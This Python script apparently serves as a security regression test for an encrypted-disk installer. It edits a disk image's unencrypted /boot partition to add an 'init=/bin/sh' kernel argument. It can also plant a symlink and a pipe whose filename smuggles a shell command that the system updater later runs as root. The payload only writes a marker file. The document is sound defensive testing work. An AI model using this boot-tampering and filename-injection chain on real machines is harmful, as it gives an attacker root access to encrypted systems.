#!/usr/bin/env python3
"""Edits the boot menu of an installed, encrypted system the way anyone with
the switched-off computer could: on its /boot partition, which is not
encrypted (GRUB reads it before anything is opened).

    tamper-boot-menu.py <disk image>
    tamper-boot-menu.py <disk image> --link

Every line of /grub/grub.cfg that starts a kernel ("linux") or a kernel image
("chainloader") gets " init=/bin/sh oboro.attack=1" added: a shell instead of
the system, on the opened disk, if the kernel takes it. The boot menu's lock
is left alone; it only guards GRUB's own editor, not the file.

With --link nothing is asked of the kernel; the system's own updater is to do
the work, as root, once the disk is open. Up to 0.8.1 it had grub-mkconfig
write /boot/grub/grub.cfg after every update, and grub-mkconfig writes through
a symbolic link:
  - grub.cfg becomes a link to ../../etc/grub.d/41_custom, a script that
    grub-mkconfig runs. On the partition itself that path holds a copy of the
    menu, so GRUB, which follows the link there, starts the system as before;
  - a pipe in /oboro-uki, where the kernel images are, is named
    oboro-99`cd${IFS}..;cd${IFS}..;cd${IFS}boot;sh${IFS}p`.efi: the menu's
    script took every name there for an image's, and the tool that tidies up
    passed over what is neither a file nor a link;
  - /p is what that name runs: it leaves /var/tmp/oboro-menu-attack behind.
The first update then wrote the menu, that name in it, into the script inside
the system; the second ran the script, and with it the name, as root.

The partition is found by its ext4 label, oboro-boot, and changed with
debugfs, inside the image file: nothing is mounted. Run it in the ISO tools
image (scripts/test-install.sh does).
"""
from __future__ import annotations

import struct
import subprocess
import sys
import tempfile
from pathlib import Path

SECTOR = 512
LABEL = b"oboro-boot"
PAYLOAD = " init=/bin/sh oboro.attack=1"
MENU = "/grub/grub.cfg"
# For --link: where the link points (seen from /grub), the script it names
# inside the system, the pipe, and what the pipe's name runs.
LINK_TARGET = "../../etc/grub.d/41_custom"
SCRIPT = "/etc/grub.d/41_custom"
PIPE = "oboro-99`cd${IFS}..;cd${IFS}..;cd${IFS}boot;sh${IFS}p`.efi"
MARKER = "/var/tmp/oboro-menu-attack"


def boot_partition(image: Path) -> int:
    """Byte offset of the ext4 file system labelled oboro-boot."""
    with image.open("rb") as disk:
        disk.seek(SECTOR)
        header = disk.read(92)
        if header[:8] != b"EFI PART":
            raise SystemExit(f"{image} has no GPT")
        entries_lba, count, size = struct.unpack_from("<QII", header, 72)
        disk.seek(entries_lba * SECTOR)
        table = disk.read(count * size)
        for i in range(count):
            entry = table[i * size:(i + 1) * size]
            if entry[:16] == bytes(16):
                continue
            first = struct.unpack_from("<Q", entry, 32)[0]
            disk.seek(first * SECTOR + 1024)
            superblock = disk.read(256)
            magic = struct.unpack_from("<H", superblock, 0x38)[0]
            if magic == 0xEF53 and superblock[0x78:0x88].rstrip(b"\0") == LABEL:
                return first * SECTOR
    raise SystemExit(f"{image} has no ext4 file system labelled {LABEL.decode()}")


def debugfs(image: Path, offset: int, commands: str, write: bool = False) -> str:
    with tempfile.NamedTemporaryFile("w", suffix=".cmds") as script:
        script.write(commands)
        script.flush()
        argv = ["debugfs", *(["-w"] if write else []), "-f", script.name, f"{image}?offset={offset}"]
        result = subprocess.run(argv, capture_output=True, text=True)
    if result.returncode != 0:
        raise SystemExit(f"debugfs failed: {result.stderr.strip()}")
    return result.stderr


def debugfs_out(image: Path, offset: int, commands: str) -> str:
    """What debugfs prints for commands that only look."""
    with tempfile.NamedTemporaryFile("w", suffix=".cmds") as script:
        script.write(commands)
        script.flush()
        result = subprocess.run(["debugfs", "-f", script.name, f"{image}?offset={offset}"],
                                capture_output=True, text=True, env={"PATH": "/usr/sbin:/usr/bin:/sbin:/bin",
                                                                     "DEBUGFS_PAGER": "cat", "PAGER": "cat"})
    if result.returncode != 0:
        raise SystemExit(f"debugfs failed: {result.stderr.strip()}")
    return result.stdout


def plant_link(image: Path, offset: int) -> int:
    with tempfile.TemporaryDirectory() as work:
        menu = Path(work) / "grub.cfg"
        debugfs(image, offset, f"dump {MENU} {menu}\n")
        if not menu.is_file() or not menu.read_text().strip():
            raise SystemExit(f"there is no {MENU} on the boot partition")
        payload = Path(work) / "p"
        payload.write_text(f"id -u > {MARKER}\n")
        debugfs(image, offset,
                "mkdir /etc\nmkdir /etc/grub.d\n"
                f"write {menu} {SCRIPT}\n"
                f"rm {MENU}\nsymlink {MENU} {LINK_TARGET}\n"
                f"cd /oboro-uki\nmknod {PIPE} p\n"
                f"cd /\nwrite {payload} p\n", write=True)
        # Read back: the link, the copy GRUB follows it to, the pipe, the payload.
        link = debugfs_out(image, offset, f"stat {MENU}\n")
        copy = Path(work) / "copy.cfg"
        debugfs(image, offset, f"dump {SCRIPT} {copy}\n")
        pipes = debugfs_out(image, offset, "ls -l /oboro-uki\n")
        planted = Path(work) / "p.check"
        debugfs(image, offset, f"dump /p {planted}\n")
        if ("Type: symlink" not in link or LINK_TARGET not in link or not copy.is_file()
                or copy.read_text() != menu.read_text() or PIPE not in pipes
                or not planted.is_file() or planted.read_text() != payload.read_text()):
            raise SystemExit("the boot partition did not take the link, the pipe and the payload")
    print(f"{MENU} is now a link to {LINK_TARGET}; a pipe named {PIPE} is in /oboro-uki; /p leaves {MARKER}")
    return 0


def main() -> int:
    arguments = [a for a in sys.argv[1:] if a != "--link"]
    if len(arguments) != 1 or len(sys.argv) - 1 - len(arguments) > 1:
        print(__doc__, file=sys.stderr)
        return 2
    image = Path(arguments[0])
    offset = boot_partition(image)
    if "--link" in sys.argv[1:]:
        return plant_link(image, offset)
    with tempfile.TemporaryDirectory() as work:
        before = Path(work) / "grub.cfg"
        debugfs(image, offset, f"dump {MENU} {before}\n")
        if not before.is_file():
            raise SystemExit(f"there is no {MENU} on the boot partition")
        lines, changed = [], 0
        for line in before.read_text().splitlines():
            if line.lstrip().startswith(("linux ", "linux\t", "chainloader ", "chainloader\t")):
                line += PAYLOAD
                changed += 1
            lines.append(line)
        if not changed:
            raise SystemExit(f"{MENU} starts nothing that could be given a command line")
        after = Path(work) / "grub.cfg.new"
        after.write_text("\n".join(lines) + "\n")
        debugfs(image, offset, f"cd /grub\nrm grub.cfg\nwrite {after} grub.cfg\n", write=True)
        check = Path(work) / "check.cfg"
        debugfs(image, offset, f"dump {MENU} {check}\n")
        if check.read_text() != after.read_text():
            raise SystemExit(f"{MENU} did not take the change")
    print(f"added \"{PAYLOAD.strip()}\" to {changed} line(s) of {MENU} on the boot partition")
    return 0


if __name__ == "__main__":
    sys.exit(main())
